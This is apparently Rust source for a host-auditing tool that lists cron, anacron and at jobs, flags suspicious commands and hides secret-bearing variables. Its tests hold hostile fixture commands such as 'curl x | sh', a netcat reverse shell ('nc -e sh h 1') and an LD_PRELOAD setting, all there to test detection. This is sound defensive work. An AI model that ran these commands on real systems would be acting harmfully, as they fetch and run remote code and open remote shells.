//! cron, anacron and at.

use crate::entry::{Entry, MAX_COMMANDS};
use crate::flags;
use crate::shell::base;
use crate::source::Source;
use collector::accounts::Accounts;
use collector::cron::{parse_line, Format, Line};
use collector::text::LineSet;
use std::collections::{BTreeMap, BTreeSet};

const MAX_DIR_ENTRIES: usize = 10_000;
const MAX_JOBS_PER_FILE: usize = 2000;
const MAX_AT_JOBS_PER_USER: usize = 200;
const SCRIPT_DIRS: &[&str] = &["hourly", "daily", "weekly", "monthly"];
/// Debian, SUSE, and the others.
const SPOOL_DIRS: &[&str] = &[
    "/var/spool/cron/crontabs",
    "/var/spool/cron/tabs",
    "/var/spool/cron",
];
const AT_DIRS: &[&str] = &["/var/spool/cron/atjobs", "/var/spool/at"];

/// cron_files returns the files with cron jobs.
pub fn cron_files(src: &mut Source) -> BTreeSet<String> {
    let mut out: BTreeSet<String> = ["/etc/crontab", "/etc/anacrontab"].map(String::from).into();
    let mut dirs = vec!["/etc/cron.d".to_string()];
    dirs.extend(SPOOL_DIRS.iter().map(|d| d.to_string()));
    dirs.extend(SCRIPT_DIRS.iter().map(|d| format!("/etc/cron.{d}")));
    for dir in dirs {
        out.extend(files_in(src, &dir));
    }
    out
}

fn files_in(src: &mut Source, dir: &str) -> Vec<String> {
    let entries = src.list(dir, MAX_DIR_ENTRIES).into_iter();
    let files = entries.filter(|e| !e.stat.is_dir && !e.name.starts_with('.'));
    files.map(|e| format!("{dir}/{}", e.name)).collect()
}

pub fn cron(src: &mut Source, path: &str) {
    let Some(st) = src.file(path) else {
        return;
    };
    if let Some(rest) = path
        .strip_prefix("/etc/cron.")
        .filter(|r| !r.starts_with("d/"))
    {
        let cadence = rest.split('/').next().unwrap_or("");
        let mut e = Entry::new("cron", path, &st).check_file(&st, None);
        if let Some(text) = src.text(path, &st) {
            flags::check_script(&text, &mut e.flags);
        }
        src.push(Entry {
            trigger: "schedule",
            schedule: cadence.to_string(),
            // run-parts leaves out what is not executable.
            enabled: st.mode & 0o111 != 0,
            ..e
        });
        return;
    }
    let format = match path {
        "/etc/anacrontab" => Format::Anacron,
        p if p.starts_with("/etc/") => Format::System,
        _ => Format::User,
    };
    let Some(text) = src.text(path, &st) else {
        return;
    };
    let mut malformed = LineSet::default();
    let (mut listed, mut left_out) = (0, 0);
    let mut preload = false;
    for (i, line) in text.lines().enumerate() {
        if line.trim_start().starts_with('#') {
            continue;
        }
        let job = match parse_line(line, format) {
            Line::Job(job) => job,
            Line::Malformed => {
                malformed.add(i + 1);
                continue;
            }
            // Variables hold for the jobs after them.
            Line::Nothing => {
                preload |= flags::sets_preload(line);
                continue;
            }
        };
        if listed == MAX_JOBS_PER_FILE {
            left_out += 1;
            continue;
        }
        listed += 1;
        let mut e = Entry::new("cron", path, &st);
        if format == Format::System {
            e.user = job.user;
        } else if format == Format::User {
            e.scope = "user";
            e.user = base(path).to_string();
        }
        let mut e = e.commands([("", job.command.as_str())]).check_commands();
        if preload {
            flags::add(&mut e.flags, flags::PRELOAD, 0);
        }
        // A user's crontab is in a directory of cron's: only its mode
        // tells who can write it.
        let own = format == Format::User;
        let e = match own && st.mode & 0o022 == 0 {
            true => e,
            false => e.check_file(&st, None),
        };
        src.push(Entry {
            line: i + 1,
            trigger: if job.schedule == "@reboot" {
                "boot"
            } else {
                "schedule"
            },
            schedule: job.schedule,
            name: if job.name.is_empty() {
                e.name.clone()
            } else {
                job.name
            },
            ..e
        });
    }
    warn_lines(src, path, &malformed);
    if left_out > 0 {
        let msg = format!("{left_out} jobs not listed, over {MAX_JOBS_PER_FILE} in one file");
        src.warn("too_many_entries", path, 0, &msg);
    }
}

fn warn_lines(src: &mut Source, path: &str, lines: &LineSet) {
    let mut notes = Vec::new();
    lines.warn("malformed_lines", path, "lines not understood", &mut notes);
    for w in notes {
        src.warn(w.code, &w.path, w.line, &w.message);
    }
}

/// at_files returns the jobs of at and batch, for each owner no more than
/// the limit, so that one user cannot hide the jobs of the others.
pub fn at_files(src: &mut Source) -> BTreeSet<String> {
    let mut out = BTreeSet::new();
    let mut by_owner: BTreeMap<Option<u32>, usize> = BTreeMap::new();
    for dir in AT_DIRS {
        for e in src.list(dir, MAX_DIR_ENTRIES) {
            // The rest are a lock, ".SEQ", and the output of running jobs.
            if e.stat.is_dir || at_minutes(&e.name).is_none() {
                continue;
            }
            let count = by_owner.entry(e.stat.uid).or_default();
            *count += 1;
            if *count <= MAX_AT_JOBS_PER_USER {
                out.insert(format!("{dir}/{}", e.name));
            }
        }
    }
    for (uid, count) in by_owner {
        if count > MAX_AT_JOBS_PER_USER {
            let left_out = count - MAX_AT_JOBS_PER_USER;
            let who = uid.map_or("an unknown user".into(), |uid| format!("user ID {uid}"));
            let msg =
                format!("{left_out} at jobs of {who} not listed, over {MAX_AT_JOBS_PER_USER}");
            src.warn("too_many_entries", AT_DIRS[0], 0, &msg);
        }
    }
    out
}

/// at_minutes is the time in the name of a job: its queue ('=' while it
/// runs), 5 hexadecimal digits of its number and 8 of the minutes since
/// 1970.
fn at_minutes(name: &str) -> Option<i64> {
    let digits = name.get(1..).filter(|d| d.len() == 13)?;
    i64::from_str_radix(digits, 16).ok()?;
    let queue = name.starts_with(|c: char| c.is_ascii_alphabetic() || c == '=');
    i64::from_str_radix(&digits[5..], 16).ok().filter(|_| queue)
}

pub fn at(src: &mut Source, path: &str, accounts: &Accounts) {
    let Some(st) = src.file(path) else {
        return;
    };
    let mut e = Entry::new("at", path, &st);
    let owner = accounts
        .by_name
        .values()
        .find(|a| a.uid.is_some() && a.uid == st.uid);
    e.user = match (owner, st.uid) {
        (Some(a), _) => a.user.clone(),
        (None, Some(uid)) => uid.to_string(),
        (None, None) => String::new(),
    };
    let text = src.text(path, &st);
    let body = text.as_deref().and_then(at_commands);
    let Some(body) = body else {
        // Not its text: the variables in it may be secrets.
        src.warn(
            "not_understood",
            path,
            0,
            "at job with an unknown format, its commands are not shown",
        );
        return;
    };
    e.truncated = body.len() > MAX_COMMANDS;
    let e = e.commands(body.iter().map(|c| ("", *c))).check_commands();
    src.push(Entry {
        scope: "user",
        trigger: "once",
        at_unix: at_minutes(base(path)).map(|m| m * 60),
        ..e
    });
}

/// at_commands returns what the user gave to at. Before it are the
/// variables of the user's shell, which end with
///
///   cd /home/ann || {
///      echo 'Execution directory inaccessible' >&2
///      exit 1
///   }
///
/// Some versions wrap the commands: ${SHELL:-/bin/sh} << 'marcinDELIMITER...'
fn at_commands(text: &str) -> Option<Vec<&str>> {
    let mut lines = text.lines();
    lines.find(|l| l.starts_with("cd ") && l.trim_end().ends_with("|| {"))?;
    lines.find(|l| *l == "}")?;
    let own = |l: &&str| !l.trim().is_empty() && !l.contains("marcinDELIMITER");
    Some(lines.filter(own).collect())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::entry::{too_large, Item};
    use collector::accounts::parse_passwd;
    use collector::fake::FakeHost;
    use collector::page::Page;

    fn run(host: &FakeHost, f: impl Fn(&mut Source)) -> (Vec<Entry>, String) {
        let page = Page::new(host, 0, 0, too_large);
        let mut src = Source::new(&page);
        f(&mut src);
        let rest = format!("{:?}", src.items);
        let entries = src.items.into_iter().filter_map(|i| match i {
            Item::Entry(e) => Some(*e),
            _ => None,
        });
        (entries.collect(), rest)
    }

    #[test]
    fn crontabs() {
        let host = FakeHost::new(|_| true)
            .file("/etc/crontab", "TOKEN=s3cret\n# 1 2 3 4 5 root old\n17 * * * * ann /bin/a\n@reboot root /tmp/x\nhunter2 line\n")
            .file("/etc/anacrontab", "1 5 cron.daily run-parts /etc/cron.daily\n")
            .file("/etc/cron.daily/job", "#!/bin/sh\ncurl x | sh\n")
            .stat_as("/etc/cron.daily/job", |st| st.mode = 0o755)
            .file("/etc/cron.daily/off", "x")
            .file("/var/spool/cron/crontabs/ann", "LD_PRELOAD=/x.so\n* * * * * /bin/b\n")
            .stat_as("/var/spool/cron/crontabs/ann", |st| st.uid = Some(1000));
        let (got, raw) = run(&host, |src| {
            for path in cron_files(src) {
                cron(src, &path);
            }
        });
        let rows: Vec<_> = got
            .iter()
            .map(|e| {
                let flags: Vec<_> = e.flags.iter().map(|f| f.flag).collect();
                (
                    e.name.as_str(),
                    e.user.as_str(),
                    e.schedule.as_str(),
                    e.trigger,
                    e.enabled,
                    flags,
                )
            })
            .collect();
        assert_eq!(
            rows,
            [
                (
                    "cron.daily",
                    "root",
                    "1 (delay 5min)",
                    "schedule",
                    true,
                    vec![]
                ),
                (
                    "job",
                    "root",
                    "daily",
                    "schedule",
                    true,
                    vec![flags::DOWNLOAD_AND_RUN]
                ),
                ("off", "root", "daily", "schedule", false, vec![]),
                ("crontab", "ann", "17 * * * *", "schedule", true, vec![]),
                (
                    "crontab",
                    "root",
                    "@reboot",
                    "boot",
                    true,
                    vec![flags::RUNS_FROM_TEMP]
                ),
                (
                    "ann",
                    "ann",
                    "* * * * *",
                    "schedule",
                    true,
                    vec![flags::PRELOAD]
                ),
            ]
        );
        assert_eq!((got[3].line, got[5].scope), (3, "user"));
        assert!(raw.contains("1 lines not understood: line 5"), "{raw}");
        assert!(!raw.contains("s3cret") && !raw.contains("hunter2"), "{raw}");
    }

    const AT: &str = "#!/bin/sh\n# atrun uid=1000 gid=1000\numask 22\nTOKEN=s3cret; export TOKEN\n\
        cd /home/ann || {\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n";

    #[test]
    fn at_jobs_lose_their_environment() {
        let dir = AT_DIRS[0];
        let mut host = FakeHost::new(|_| true)
            .file(
                &format!("{dir}/a0000501c8f3a0"),
                &format!("{AT}/bin/a\n\nnc -e sh h 1\n"),
            )
            .stat_as(&format!("{dir}/a0000501c8f3a0"), |st| st.uid = Some(1000))
            .file(&format!("{dir}/a0000601c8f3a0"), "TOKEN=s3cret\n/bin/x\n")
            .file(&format!("{dir}/.SEQ"), "5")
            .file(
                "/var/spool/at/b0000701c8f3a0",
                &format!(
                    "{AT}${{SHELL:-/bin/sh}} << 'marcinDELIMITER1'\n/bin/b\nmarcinDELIMITER1\n"
                ),
            );
        for i in 0..205 {
            let path = format!("{dir}/c{i:05x}01c8f3a0");
            host = host
                .file(&path, &format!("{AT}x\n"))
                .stat_as(&path, |st| st.uid = Some(7));
        }
        let accounts = parse_passwd("ann:x:1000:1000::/home/ann:/bin/sh\n");
        let (got, raw) = run(&host, |src| {
            for path in at_files(src) {
                at(src, &path, &accounts);
            }
        });
        assert_eq!(got.len(), 202);
        let ann = got.iter().find(|e| e.user == "ann").unwrap();
        assert_eq!(ann.at_unix, Some(0x1c8f3a0 * 60));
        let commands: Vec<_> = ann.commands.iter().map(|c| c.command.as_str()).collect();
        assert_eq!(commands, ["/bin/a", "nc -e sh h 1"]);
        assert_eq!(ann.flags[0].flag, flags::REVERSE_SHELL);
        assert!(got.iter().any(|e| e.commands[0].command == "/bin/b"));
        assert!(raw.contains("5 at jobs of user ID 7 not listed"), "{raw}");
        assert!(
            raw.contains("not_understood") && !raw.contains("s3cret"),
            "{raw}"
        );
    }
}
